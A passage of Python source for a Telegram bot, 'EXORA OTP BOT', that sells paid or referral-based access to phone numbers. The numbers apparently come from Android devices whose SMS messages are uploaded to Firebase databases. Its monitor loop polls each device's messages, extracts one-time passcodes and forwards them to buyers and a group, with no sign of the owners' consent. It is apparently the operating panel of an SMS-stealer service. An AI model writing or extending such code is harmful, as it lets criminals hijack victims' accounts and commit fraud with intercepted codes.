        return InlineKeyboardButton(_bold(text), callback_data=callback_data)


# ============================================================
# SESSION STATE
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
bot_instance: Optional[Bot] = None


async def _ensure_session(uid: int) -> dict:
    sess = user_sessions.get(uid)
    if not sess:
        sess = {
            "devices": {},
            "device_list": [],
            "current_device": "",
            "page": 0,
            "pending_plan": None,
        }
        user_sessions[uid] = sess
    return sess


def touch_sms_monitor(uid: int):
    st = sms_monitor_state.get(uid)
    if st:
        st["last_activity"] = time.monotonic()


# ============================================================
# FORCE JOIN + CAPTCHA
# ============================================================
def _is_member_status(status: str) -> bool:
    return status in {"member", "administrator", "creator"}


async def check_force_join(bot, user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    if not REQUIRED_CHANNELS:
        return True
    for ch in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=ch["id"], user_id=user_id)
            if not _is_member_status(member.status):
                return False
        except Exception:
            return False
    return True


async def get_unjoined_channels(bot, user_id: int) -> List[dict]:
    if user_id in ADMIN_IDS:
        return []
    out = []
    for ch in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=ch["id"], user_id=user_id)
            if not _is_member_status(member.status):
                out.append(ch)
        except Exception:
            out.append(ch)
    return out


def build_force_join_kb(unjoined: List[dict]) -> InlineKeyboardMarkup:
    rows = []
    for ch in unjoined:
        rows.append([InlineKeyboardButton(
            f"JOIN —{ch.get('label', ch['id'])[:25]}",
            url=ch.get("url") or f"https://t.me/{str(ch['id']).lstrip('@')}")])
    rows.append([styled_button("CHECK MEMBERSHIP", "force_verify", "success")])
    return InlineKeyboardMarkup(rows)


def _new_math_captcha():
    a = random.randint(2, 20)
    b = random.randint(2, 20)
    op = random.choice(("+", "-", "×"))
    ans = a + b if op == "+" else a - b if op == "-" else a * b
    if ans < 0:
        a, b = max(a, b), min(a, b)
        op = "-"
        ans = a - b
    return f"{a} {op} {b}", ans


# ============================================================
# SEQUENTIAL SEND
# ============================================================
async def send_new_message(bot, chat_id: int, text: str,
                           reply_markup=None, parse_mode="HTML"):
    try:
        return await bot.send_message(
            chat_id=chat_id, text=text, parse_mode=parse_mode,
            reply_markup=reply_markup)
    except Exception as exc:
        logger.error("send_new_message failed chat=%s err=%s", chat_id, exc)
        return None


async def send_blockquote(bot, chat_id: int, raw_text: str, reply_markup=None):
    return await send_new_message(
        bot, chat_id, _bold_blockquote(raw_text), reply_markup=reply_markup)


async def send_photo_new(bot, chat_id: int, photo: str, caption: str,
                         reply_markup=None):
    try:
        return await bot.send_photo(
            chat_id=chat_id, photo=photo, caption=caption,
            parse_mode="HTML", reply_markup=reply_markup)
    except Exception as exc:
        logger.warning("send_photo_new failed: %s", exc)
        return await send_new_message(bot, chat_id, caption, reply_markup=reply_markup)


# ============================================================
# MENUS (ROYAL GOLD)
# ============================================================
def main_menu_kb(uid: int) -> InlineKeyboardMarkup:
    rows = [
        [
            styled_button("📱 MY DEVICES", "my_devices", "primary"),
            styled_button("💎 BUY ACCESS", "buy_access", "success"),
        ],
        [
            styled_button("🎁 REFER & EARN", "refer_earn", "success"),
            styled_button("👤 PROFILE", "profile", "primary"),
        ],
    ]
    if uid in ADMIN_IDS:
        rows.append([styled_button("👑 ADMIN PANEL", "admin_panel", "danger")])
    return InlineKeyboardMarkup(rows)


def welcome_text(uid: int, first_name: str) -> str:
    rec = _ensure_user_record(uid)
    remain = format_remaining_time(uid)
    ref_link = f"https://t.me/{BOT_USERNAME}?start=ref_{uid}"
    ref_count = rec.get("referral_count", 0)
    is_admin = uid in ADMIN_IDS
    access_label = "💎 Premium Access" if is_admin else "👤 Standard Access"
    status_label = "🟢 Active" if has_access(uid) else "🔴 Expired"
    return (
        f"👑 𝐄𝐗𝐎𝐑𝐀 𝐎𝐓𝐏 𝐁𝐎𝐓 🤖\n"
        f"{_gold_line()}\n\n"
        f"👋 𝐖𝐄𝐋𝐂𝐎𝐌𝐄 𝐓𝐎 𝐄𝐗𝐎𝐑𝐀, {first_name}\n\n"
        f"{access_label}\n"
        f"🟢 𝐀𝐜𝐜𝐨𝐮𝐧𝐭 𝐒𝐭𝐚𝐭𝐮𝐬 : {status_label}\n"
        f"⏳ 𝐑𝐞𝐦𝐚𝐢𝐧𝐢𝐧𝐠 : {remain}\n"
        f"👥 𝐓𝐨𝐭𝐚𝐥 𝐑𝐞𝐟𝐞𝐫𝐫𝐚𝐥𝐬 : {ref_count}\n"
        f"⏱ 𝐒𝐞𝐬𝐬𝐢𝐨𝐧 𝐑𝐮𝐥𝐞 : 10 𝐌𝐢𝐧 / 𝐍𝐮𝐦𝐛𝐞𝐫\n\n"
        f"🔗 𝐘𝐎𝐔𝐑 𝐋𝐈𝐍𝐊 :\n{ref_link}\n\n"
        f"🎁 1 𝐑𝐄𝐅𝐄𝐑 = 30 𝐌𝐈𝐍𝐔𝐓𝐄𝐒\n⚡"
    )


def access_expired_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [styled_button("🛒 BUY ACCESS", "buy_access", "success")],
        [styled_button("👥 REFERRAL", "refer_earn", "primary")],
    ])


def packages_kb() -> InlineKeyboardMarkup:
    rows = []
    pkgs = BOT_SETTINGS.get("packages", DEFAULT_PACKAGES)
    for key, p in pkgs.items():
        hours = p.get("hours", 0)
        price = p.get("price", 0)
        label = p.get("label") or f"{hours} Hours"
        rows.append([styled_button(
            f"💎 {label} — ₹{price}", f"pkg_select:{key}", "success")])
    rows.append([styled_button("🏆 LEADERBOARD", "leaderboard:0", "primary")])
    rows.append([styled_button("↩ BACK", "back_main", "danger")])
    return InlineKeyboardMarkup(rows)


def plan_selected_kb(plan_key: str, price: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [styled_button(f"💳 PAY WITH UPI QR (₹{price})", f"pay_upi:{plan_key}", "primary")],
        [styled_button("↩ BACK TO PACKAGES", "buy_access", "danger")],
    ])


def payment_kb(plan_key: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [styled_button("✅ SUBMIT PROOF", f"submit_proof:{plan_key}", "success")],
        [styled_button("↩ BACK TO PACKAGES", "buy_access", "danger")],
    ])


# ============================================================
# ACCESS MIDDLEWARE
# ============================================================
async def require_access_or_send(update: Update, context: ContextTypes.DEFAULT_TYPE,
                                  *, chat_id: int = None) -> bool:
    bot = context.bot
    user = update.effective_user
    uid = user.id
    if chat_id is None:
        chat_id = (update.effective_chat.id if update.effective_chat
                   else update.callback_query.message.chat_id)

    if maintenance_mode and uid not in ADMIN_IDS:
        await send_blockquote(bot, chat_id,
            "🛠️ 𝐄𝐗𝐎𝐑𝐀 𝐎𝐓𝐏 𝐁𝐎𝐓\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            "🔒 𝐁𝐎𝐓 𝐌𝐀𝐈𝐍𝐓𝐄𝐍𝐀𝐍𝐂𝐄 𝐌𝐎𝐃𝐄\n⚡")
        return False

    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        joined = await check_force_join(bot, uid)
        user_access_state[uid] = joined
        if not joined:
            verified_access_users.discard(uid)
            context.user_data.pop("force_join_captcha", None)
            context.user_data.pop("force_join_verified", None)
            unjoined = await get_unjoined_channels(bot, uid)
            kb = build_force_join_kb(unjoined)
            await send_blockquote(
                bot, chat_id,
                "📡 𝐂𝐇𝐀𝐍𝐍𝐄𝐋 𝐉𝐎𝐈𝐍 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃\n\n"
                "𝐉𝐨𝐢𝐧 𝐚𝐥𝐥 𝐜𝐡𝐚𝐧𝐧𝐞𝐥𝐬, 𝐭𝐡𝐞𝐧 𝐭𝐚𝐩 𝐂𝐇𝐄𝐂𝐊 𝐌𝐄𝐌𝐁𝐄𝐑𝐒𝐇𝐈𝐏.\n⚡",
                reply_markup=kb)
            return False

        if (captcha_enabled and uid not in ADMIN_IDS
                and uid not in verified_access_users
                and not context.user_data.get("force_join_verified")):
            q_text, ans = _new_math_captcha()
            context.user_data["force_join_captcha"] = ans
            await send_blockquote(
                bot, chat_id,
                f"🔐 𝐕𝐄𝐑𝐈𝐅𝐘 𝐂𝐀𝐏𝐓𝐂𝐇𝐀\n\n𝐒𝐨𝐥𝐯𝐞: {q_text} = ?\n⚡")
            return False

    if uid not in ADMIN_IDS and not has_access(uid):
        if claim_new_user_trial(uid):
            await send_blockquote(
                bot, chat_id,
                "🎁 𝐅𝐑𝐄𝐄 𝐓𝐑𝐈𝐀𝐋 𝐀𝐂𝐓𝐈𝐕𝐀𝐓𝐄𝐃\n\n"
                f"⏳ {NEW_USER_TRIAL_MINUTES} 𝐌𝐢𝐧𝐮𝐭𝐞𝐬 𝐅𝐫𝐞𝐞 𝐀𝐜𝐜𝐞𝐬𝐬\n⚡")
            return True
        ref_link = f"https://t.me/{BOT_USERNAME}?start=ref_{uid}"
        expired_msg = (
            "👑 𝐄𝐗𝐎𝐑𝐀 𝐎𝐓𝐏 𝐁𝐎𝐓\n\n"
            "⏳ 𝐀𝐂𝐂𝐄𝐒𝐒 𝐄𝐗𝐏𝐈𝐑𝐄𝐃\n\n"
            "🔒 𝐘𝐨𝐮𝐫 𝐚𝐜𝐜𝐞𝐬𝐬 𝐡𝐚𝐬 𝐞𝐱𝐩𝐢𝐫𝐞𝐝.\n\n"
            "Your access has expired. Renew your access to continue using the bot services.\n\n"
            "💎 1 𝐑𝐄𝐅𝐄𝐑 = 30 𝐌𝐈𝐍𝐔𝐓𝐄𝐒 𝐀𝐂𝐂𝐄𝐒𝐒\n\n"
            f"🔗 𝐘𝐎𝐔𝐑 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋 𝐋𝐈𝐍𝐊 :\n{ref_link}\n\n"
            "📢 Share this link with your friends to get access!\n⚡"
        )
        await send_blockquote(bot, chat_id, expired_msg,
                              reply_markup=access_expired_kb())
        return False

    return True


# ============================================================
# START
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    first_name = update.effective_user.first_name or "User"
    username = update.effective_user.username or str(uid)
    chat_id = update.effective_chat.id

    if uid not in known_users:
        known_users.add(uid)
        _save_user_ids()

    _ensure_user_record(uid)
    context.user_data.pop("force_join_captcha", None)
    context.user_data.pop("force_join_verified", None)
    await _ensure_session(uid)

    if update.message and update.message.text and " " in update.message.text:
        parts = update.message.text.split(maxsplit=1)
        if len(parts) > 1 and parts[1].startswith("ref_"):
            try:
                referrer_id = int(parts[1][4:])
                res = await process_referral(referrer_id, uid)
                if res.get("success"):
                    ref_msg = (
                        "🎉 𝐍𝐄𝐖 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋\n\n"
                        f"👤 @{username}\n"
                        f"⏳ +{REFERRAL_MINUTES} 𝐌𝐈𝐍𝐔𝐓𝐄𝐒\n"
                        f"📊 𝐀𝐂𝐂𝐄𝐒𝐒 : {res.get('referrer_remaining', 'N/A')}\n⚡"
                    )
                    await send_blockquote(context.bot, referrer_id, ref_msg)
            except Exception:
                pass

    if not await require_access_or_send(update, context, chat_id=chat_id):
        return

    await send_blockquote(
        context.bot, chat_id,
        welcome_text(uid, first_name),
        reply_markup=main_menu_kb(uid))


# ============================================================
# FORCE VERIFY + CAPTCHA INPUT
# ============================================================
async def force_verify_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    first_name = q.from_user.first_name or "User"
    chat_id = q.message.chat_id

    if maintenance_mode and uid not in ADMIN_IDS:
        await send_blockquote(context.bot, chat_id, "🛠️ 𝐌𝐀𝐈𝐍𝐓𝐄𝐍𝐀𝐍𝐂𝐄 𝐎𝐍\n⚡")
        return

    joined = await check_force_join(context.bot, uid)
    user_access_state[uid] = joined

    if joined:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        context.user_data.pop("force_join_verified", None)
        if captcha_enabled and uid not in ADMIN_IDS:
            q_text, ans = _new_math_captcha()
            context.user_data["force_join_captcha"] = ans
            await send_blockquote(
                context.bot, chat_id,
                f"🔐 𝐕𝐄𝐑𝐈𝐅𝐘 𝐂𝐀𝐏𝐓𝐂𝐇𝐀\n\n𝐒𝐨𝐥𝐯𝐞: {q_text} = ?\n⚡")
        else:
            if not await require_access_or_send(update, context, chat_id=chat_id):
                return
            await send_blockquote(
                context.bot, chat_id,
                welcome_text(uid, first_name),
                reply_markup=main_menu_kb(uid))
    else:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        unjoined = await get_unjoined_channels(context.bot, uid)
        kb = build_force_join_kb(unjoined)
        await send_blockquote(
            context.bot, chat_id,
            "❌ 𝐉𝐎𝐈𝐍 𝐀𝐋𝐋 𝐂𝐇𝐀𝐍𝐍𝐄𝐋𝐒 𝐅𝐈𝐑𝐒𝐓!\n\n"
            "𝐉𝐨𝐢𝐧 𝐚𝐥𝐥 𝐜𝐡𝐚𝐧𝐧𝐞𝐥𝐬, 𝐭𝐡𝐞𝐧 𝐭𝐚𝐩 𝐂𝐇𝐄𝐂𝐊 𝐌𝐄𝐌𝐁𝐄𝐑𝐒𝐇𝐈𝐏.\n⚡",
            reply_markup=kb)


async def captcha_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if "force_join_captcha" not in context.user_data:
        return
    raw = (update.message.text or "").strip()
    chat_id = update.effective_chat.id
    uid = update.effective_user.id
    try:
        ans = int(re.sub(r"\D", "", raw))
    except ValueError:
        await send_blockquote(context.bot, chat_id,
            "❌ 𝐖𝐑𝐎𝐍𝐆 𝐀𝐍𝐒𝐖𝐄𝐑\n\nSirf number bhejein.\n⚡")
        return
    if ans != context.user_data.get("force_join_captcha"):
        q_text, new_ans = _new_math_captcha()
        context.user_data["force_join_captcha"] = new_ans
        await send_blockquote(context.bot, chat_id,
            f"❌ 𝐖𝐑𝐎𝐍𝐆 𝐀𝐍𝐒𝐖𝐄𝐑\n\n𝐒𝐨𝐥𝐯𝐞: {q_text} = ?\n⚡")
        return

    context.user_data.pop("force_join_captcha", None)
    context.user_data["force_join_verified"] = True
    verified_access_users.add(uid)

    await send_blockquote(context.bot, chat_id,
        "✅ 𝐂𝐀𝐏𝐓𝐂𝐇𝐀 𝐕𝐄𝐑𝐈𝐅𝐈𝐄𝐃\n⚡")

    if not await require_access_or_send(update, context, chat_id=chat_id):
        return

    await send_blockquote(
        context.bot, chat_id,
        welcome_text(uid, update.effective_user.first_name or "User"),
        reply_markup=main_menu_kb(uid))


# ============================================================
# SMS MONITOR (STRICT OTP-ONLY, VALID PHONE ONLY, NO HASH)
# ============================================================
def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "receivedTime", "sentTime",
                  "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


def _format_otp_time_block(m: dict, ts_key: str, fb_tag: str) -> str:
    raw_time = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "date", "receivedTime", "received_at",
                  "sentTime", "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                raw_time = str(v).strip()
                break
    if raw_time and re.fullmatch(r"\d+", raw_time):
        n = int(raw_time)
        if n > 10**12:
            n = n // 1000
        try:
            dt = datetime.fromtimestamp(n)
            date_part = dt.strftime("%d-%m-%Y")
            time_part = dt.strftime("%I:%M %p")
        except Exception:
            date_part = raw_time
            time_part = ""
    else:
        date_part = raw_time or _extract_msg_time(m, ts_key)
        time_part = ""
    if time_part:
        return f"{date_part} | {time_part} • 🌐 {fb_tag}"
    return f"{date_part} • 🌐 {fb_tag}"


async def _sms_monitor_loop(bot, uid: int, chat_id: int, device_id: str,
                             unlimited: bool = True,
                             baseline_fingerprints=None,
                             fb_url: str = "", state: dict = None):
    started = time.monotonic()
    seen_fingerprints = set(baseline_fingerprints or ())
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        tag, real_cid = _parse_prefixed(device_id)
        real_cid = real_cid.strip()
        resolved_fb_url = fb_url or (state or {}).get("fb_url") or _find_fb_url_by_tag(tag)
        if not resolved_fb_url:
            return
        url_with_query = build_fb_endpoint(
            resolved_fb_url, f"messages/{real_cid}",
            query='orderBy="$key"&limitToLast=50')
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")
        while True:
            if not unlimited and (time.monotonic() - started >= SMS_MONITOR_DURATION):
                break
            cur_state = sms_monitor_state.get(uid)
            if cur_state is None or cur_state is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                last_act = cur_state.get("last_activity", started)
                if (time.monotonic() - last_act) >= SMS_MONITOR_IDLE_TIMEOUT:
                    break
            if uid not in ADMIN_IDS and not has_access(uid):
                break
            data, status, _ = await fb_get_json(session, url_with_query, retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                data, status, _ = await fb_get_json(session, url_plain, retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue
            pairs = _newest_with_keys(data, limit=50)
            current_fps = [(k, m, _msg_fingerprint(k, m)) for k, m in pairs]
            new_msgs = [(k, m, fp) for k, m, fp in current_fps
                        if fp not in seen_fingerprints]
            new_msgs.sort(key=lambda x: str(x[0]))
            for ts_key, m, fp in new_msgs:
                if fp in seen_fingerprints:
                    continue
                body = _extract_msg_body(m) or ""
                otp = _extract_otp(body)
                # STRICT OTP-ONLY: OTP nahi mila to skip (N/A kabhi nahi)
                if not otp:
                    seen_fingerprints.add(fp)
                    continue

                # Valid phone number hi allowed; hash/CID kabhi show nahi hoga
                dev_info = user_sessions.get(uid, {}).get("devices", {}).get(device_id, {})
                if not dev_info:
                    dev_info = _all_valid_devices().get(device_id, {})
                phone = str(dev_info.get("phone") or "").strip()
                if not _is_valid_phone(phone):
                    seen_fingerprints.add(fp)
                    continue

                sender = _extract_msg_sender(m)
                time_line = _format_otp_time_block(m, ts_key, tag)

                otp_block = (
                    "⚡ 𝐋𝐈𝐕𝐄 𝐎𝐓𝐏 𝐑𝐄𝐂𝐄𝐈𝐕𝐄𝐃\n\n"
                    f"📱 𝐍𝐮𝐦𝐛𝐞𝐫 » {phone}\n"
                    f"👤 𝐅𝐫𝐨𝐦 » {sender}\n"
                    f"🕒 𝐓𝐢𝐦𝐞 » {time_line}\n\n"
                    f"{body}\n\n"
                    f"🔑 𝐎𝐓𝐏 𝐂𝐎𝐃𝐄 » {otp}\n⚡"
                )
                logger.info("[OTP FOUND] uid=%s phone=%s otp=%s", uid, phone, otp)
                await send_blockquote(bot, chat_id, otp_block)
                seen_fingerprints.add(fp)

                otp_group_id = BOT_SETTINGS.get("otp_group_id", "")
                if otp_group_id:
                    try:
                        await send_blockquote(bot, otp_group_id, otp_block)
                    except Exception as exc:
                        logger.warning("OTP group send failed: %s", exc)

            if len(seen_fingerprints) > 500:
                seen_fingerprints = set(fp for _, _, fp in current_fps)
            await asyncio.sleep(SMS_MONITOR_INTERVAL)
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        logger.error("SMS monitor error: %s", exc)
    finally:
        try:
            await session.close()
        except Exception:
            pass
        cur = sms_monitor_state.get(uid)
        if cur is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)


def start_sms_monitor(bot, uid: int, chat_id: int, device_id: str,
                       unlimited: bool = True, baseline_fingerprints=None,
                       fb_url: str = ""):
    stop_sms_monitor(uid)
    now = time.monotonic()
    state = {
        "device_id": device_id,
        "chat_id": chat_id,
        "sent_message_ids": [],
        "bot": bot,
        "unlimited": unlimited,
        "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url,
        "last_activity": now,
    }
    sms_monitor_state[uid] = state
    task = asyncio.create_task(_sms_monitor_loop(
        bot, uid, chat_id, device_id, unlimited=unlimited,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=fb_url, state=state))
    sms_monitor_tasks[uid] = task


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        p = device_id.split("|", 1)
        return p[0].strip(), p[1].strip()
    return "", device_id.strip()


def _find_fb_url_by_tag(tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    return None


# ============================================================
# DEVICES UI (ONLY VALID OTP-ACTIVE NUMBERS)
# ============================================================
def _all_valid_devices() -> Dict[str, dict]:
    devs = dict(global_device_cache.get("devices") or {})
    out = {}
    for k, v in devs.items():
        if not isinstance(v, dict):
            continue
        cid = str(v.get("real_cid") or k.split("|")[-1]).strip()
        phone = str(v.get("phone") or "").strip()
        # Sirf valid 10-digit number accept; CID hash fallback hata diya
        if not _is_valid_phone(phone):
            continue
        vv = dict(v)
        vv["phone"] = phone
        vv["real_cid"] = cid
        out[k] = vv
    return out


def _build_device_list_ui(keys: List[str], devs: Dict[str, dict],
                          page: int) -> Tuple[str, InlineKeyboardMarkup]:
    total = len(keys)
    total_pages = max(1, (total + 7) // 8)
    page = max(0, min(page, total_pages - 1))
    start = page * 8
    page_keys = keys[start:start + 8]
    rows = []
    for i in range(0, len(page_keys), 2):
        row = []
        for j in range(2):
            idx = start + i + j
            if idx < len(keys):
                did = keys[idx]
                info = devs.get(did, {})
                label = f"⚡ {info.get('phone') or '—'}"
                row.append(styled_button(label[:24], f"devpick:{idx}", "success"))
        if row:
            rows.append(row)
    rows.append([
        styled_button(f"📄 {page + 1}/{total_pages}", "noop", "primary"),
        styled_button("NEXT ▶️", f"devpage:{page + 1}", "primary"),
    ])
    rows.append([styled_button("🔄 REFRESH", "dev_refresh", "primary")])
    rows.append([styled_button("« BACK TO MAIN MENU", "back_main", "danger")])

    text = (
        "📞 𝐎𝐓𝐏 𝐀𝐂𝐓𝐈𝐕𝐄 𝐍𝐔𝐌𝐁𝐄𝐑𝐒\n\n"
        f"🟢 𝐎𝐓𝐏 𝐀𝐂𝐓𝐈𝐕𝐄 : {total}\n"
        f"📊 𝐓𝐎𝐓𝐀𝐋 𝐍𝐔𝐌𝐁𝐄𝐑𝐒 : {total}\n\n"
        "⚡ 𝐓𝐚𝐩 𝐚𝐧𝐲 𝐧𝐮𝐦𝐛𝐞𝐫 𝐛𝐞𝐥𝐨𝐰 𝐭𝐨 𝐨𝐩𝐞𝐧 𝐢𝐭𝐬 𝐝𝐞𝐭𝐚𝐢𝐥𝐬 𝐚𝐧𝐝 𝐎𝐓𝐏 𝐨𝐩𝐭𝐢𝐨𝐧𝐬."
    )
    return text, InlineKeyboardMarkup(rows)


async def my_devices_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer("Loading devices...")
    logger.info("[MY DEVICES] clicked by %s", uid)
    try:
        if not await require_access_or_send(update, context, chat_id=chat_id):
            return

        touch_sms_monitor(uid)
        sess = await _ensure_session(uid)
        devs = _all_valid_devices()
        if not devs:
            await refresh_global_device_cache()
            devs = _all_valid_devices()
        if not devs and global_fb_list:
            devs = await fetch_devices_all_firebases(
                global_fb_list, only_online=True, only_otp_active=True)
            if devs:
                per_fb = {}
                for url, tag in global_fb_list:
                    per_fb[tag] = {"online": 0, "offline": 0}
                for k, v in devs.items():
                    tag = str(v.get("fb_tag") or "?")
                    per_fb.setdefault(tag, {"online": 0, "offline": 0})
                    per_fb[tag]["online"] += 1
                global_device_cache.update({
                    "devices": devs,
                    "online_count": len(devs),
                    "offline_count": 0,
                    "per_fb": per_fb,
                    "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                })
                _save_global_device_cache(global_device_cache)

        if not devs:
            await send_blockquote(
                context.bot, chat_id,
                "⚠️ 𝐍𝐎 𝐎𝐓𝐏 𝐀𝐂𝐓𝐈𝐕𝐄 𝐍𝐔𝐌𝐁𝐄𝐑𝐒\n\n"
                "Abhi kisi bhi valid number par OTP active nahi hai.\n⚡")
            return

        keys = list(devs.keys())
        sess["devices"] = devs
        sess["device_list"] = keys
        sess["page"] = 0
        text, kb = _build_device_list_ui(keys, devs, 0)
        await send_blockquote(context.bot, chat_id, text, reply_markup=kb)
    except Exception as exc:
        logger.error("my_devices error: %s", exc)
        await send_blockquote(
            context.bot, chat_id,
            f"❌ 𝐃𝐄𝐕𝐈𝐂𝐄 𝐋𝐎𝐀𝐃 𝐄𝐑𝐑𝐎𝐑\n\n{html_escape(str(exc)[:120])}\n⚡")


async def devices_page_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    if not await require_access_or_send(update, context, chat_id=chat_id):
        return
    touch_sms_monitor(uid)
    sess = await _ensure_session(uid)
    try:
        page = int(q.data.split(":", 1)[1])
    except Exception:
        page = 0
    devs = sess.get("devices") or _all_valid_devices()
    keys = sess.get("device_list") or list(devs.keys())
    if not keys:
        await my_devices_callback(update, context)
        return
    text, kb = _build_device_list_ui(keys, devs, page)
    await send_blockquote(context.bot, chat_id, text, reply_markup=kb)


async def dev_refresh_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer("Refreshing...")
    try:
        if not await require_access_or_send(update, context, chat_id=chat_id):
            return
        touch_sms_monitor(uid)
        await refresh_global_device_cache()
        sess = await _ensure_session(uid)
        devs = _all_valid_devices()
        sess["devices"] = devs
        sess["device_list"] = list(devs.keys())
        sess["page"] = 0
        if not devs:
            await send_blockquote(
                context.bot, chat_id,
                "⚠️ 𝐍𝐎 𝐎𝐓𝐏 𝐀𝐂𝐓𝐈𝐕𝐄 𝐍𝐔𝐌𝐁𝐄𝐑𝐒\n\n"
                "Abhi kisi bhi valid number par OTP active nahi hai.\n⚡")
            return
        text, kb = _build_device_list_ui(sess["device_list"], devs, 0)
        await send_blockquote(context.bot, chat_id, text, reply_markup=kb)
    except Exception as exc:
        logger.error("dev_refresh error: %s", exc)
        await send_blockquote(
            context.bot, chat_id,
            f"❌ 𝐑𝐄𝐅𝐑𝐄𝐒𝐇 𝐄𝐑𝐑𝐎𝐑\n\n{html_escape(str(exc)[:120])}\n⚡")


async def devpick_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer("Opening device...")
    if not await require_access_or_send(update, context, chat_id=chat_id):
        return
    touch_sms_monitor(uid)
    sess = await _ensure_session(uid)
    try:
        idx = int(q.data.split(":", 1)[1])
    except Exception:
        idx = -1

    keys = sess.get("device_list") or []
    devs = sess.get("devices") or {}
    if not keys or not devs:
        devs = _all_valid_devices()
        keys = list(devs.keys())
        sess["devices"] = devs
        sess["device_list"] = keys

    if idx < 0 or idx >= len(keys):
        await send_blockquote(context.bot, chat_id,
            "❌ 𝐍𝐔𝐌𝐁𝐄𝐑 𝐍𝐎𝐓 𝐅𝐎𝐔𝐍𝐃\n\nRefresh karke dubara try karein.\n⚡")
        return

    device_id = keys[idx]
    info = devs.get(device_id)
    if not info or not _is_valid_phone(info.get("phone")):
        await send_blockquote(context.bot, chat_id,
            "❌ 𝐍𝐔𝐌𝐁𝐄𝐑 𝐍𝐎𝐓 𝐅𝐎𝐔𝐍𝐃\n\nRefresh karke dubara try karein.\n⚡")
        return

    sess["current_device"] = device_id
    await _show_device_panel(context, uid, chat_id, device_id, info, page=sess.get("page", 0))


async def _show_device_panel(context, uid: int, chat_id: int,
                             device_id: str, info: dict, page: int = 0):
    phone = str(info.get("phone") or "").strip()
    if not _is_valid_phone(phone):
        await send_blockquote(context.bot, chat_id,
            "❌ 𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐍𝐔𝐌𝐁𝐄𝐑\n⚡")
        return
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")
    raw = info.get("raw") or {}
    battery = _get_raw_attr(raw, ("battery", "batteryLevel", "battery_level", "bat"))
    if battery and battery != "—":
        try:
            battery = f"{int(float(battery))}%"
        except (TypeError, ValueError):
            pass
    network = _get_raw_attr(raw, ("network", "operator", "carrier", "simOperator"))
    android = _get_raw_attr(raw, ("android", "androidVersion", "os", "sdk", "version"))

    text = (
        "🎲 𝐍𝐔𝐌𝐁𝐄𝐑 𝐆𝐄𝐍𝐄𝐑𝐀𝐓𝐄𝐃\n\n"
        f"📞 𝐏𝐇𝐎𝐍𝐄     › {phone}\n"
        "📡 𝐒𝐓𝐀𝐓𝐔𝐒    › 🟢 ONLINE\n"
        f"📞 𝐍𝐄𝐓𝐖𝐎𝐑𝐊  › {network}\n"
        f"🤖 𝐀𝐍𝐃𝐑𝐎𝐈𝐃   › {android}\n"
        f"🔋 𝐁𝐀𝐓𝐓𝐄𝐑𝐘  › {battery}\n\n"
        "📡 𝐌𝐎𝐍𝐈𝐓𝐎𝐑 𝐒𝐓𝐀𝐓𝐔𝐒\n"
        "✅ 𝐎𝐓𝐏 𝐌𝐎𝐍𝐈𝐓𝐎𝐑 › ACTIVE\n"
        "💬 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 › ON"
    )
    kb = InlineKeyboardMarkup([
        [styled_button(f"📋 COPY NUMBER", f"copynum:{phone}", "primary")],
        [
